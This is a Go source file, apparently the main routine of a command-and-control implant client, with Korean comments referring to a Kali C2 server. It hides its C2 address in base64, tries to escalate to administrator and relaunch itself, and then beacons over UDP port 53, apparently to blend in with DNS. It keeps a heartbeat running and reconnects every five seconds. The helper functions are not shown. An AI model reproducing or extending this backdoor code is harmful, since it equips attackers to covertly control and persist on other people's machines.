package main

import (
	"encoding/base64"
	"flag"
	"log"
	"net"
	"time"

	"rhkwp/protocol"
)

const quicPort = 443

// C2 주소: 빌드 시 -ldflags "-X main.defaultServer=<base64>" 로 주입 (기본 192.168.204.128)
var defaultServer = "MTkyLjE2OC4yMDQuMTI4"

func serverAddr(v string) string {
	if b, err := base64.StdEncoding.DecodeString(v); err == nil {
		return string(b)
	}
	return v
}

func main() {
	remote := flag.String("server", serverAddr(defaultServer), "kali C2 주소")
	retried := flag.Bool("elevated", false, "내부용: 재실행 루프 방지")
	flag.Parse()
	if needsElevation(isElevated(), *retried) {
		if err := elevate(); err != nil {
			log.Printf("elevation failed, continuing unelevated: %v", err)
		} else {
			return // 관리자 인스턴스가 이어받음
		}
	}
	ip := net.ParseIP(*remote)
	if ip == nil {
		log.Fatalf("bad server ip: %s", *remote)
	}
	uc, err := net.DialUDP("udp4", nil, &net.UDPAddr{IP: ip, Port: 53})
	if err != nil {
		log.Fatal(err)
	}
	c := &client{conn: uc, host: ip, defrag: protocol.NewDefrag()}
	for {
		c.hello()
		sid, _ := c.getSession()
		log.Printf("session %04x established", sid)
		stop := make(chan struct{})
		go c.beatLoop(stop)
		err := c.loop()
		close(stop)
		log.Printf("disconnected (%v), re-register in 5s", err)
		c.mu.Lock()
		c.defrag = protocol.NewDefrag()
		c.mu.Unlock()
		// ponytail: 5s 고정 재접속
		time.Sleep(5 * time.Second)
	}
}
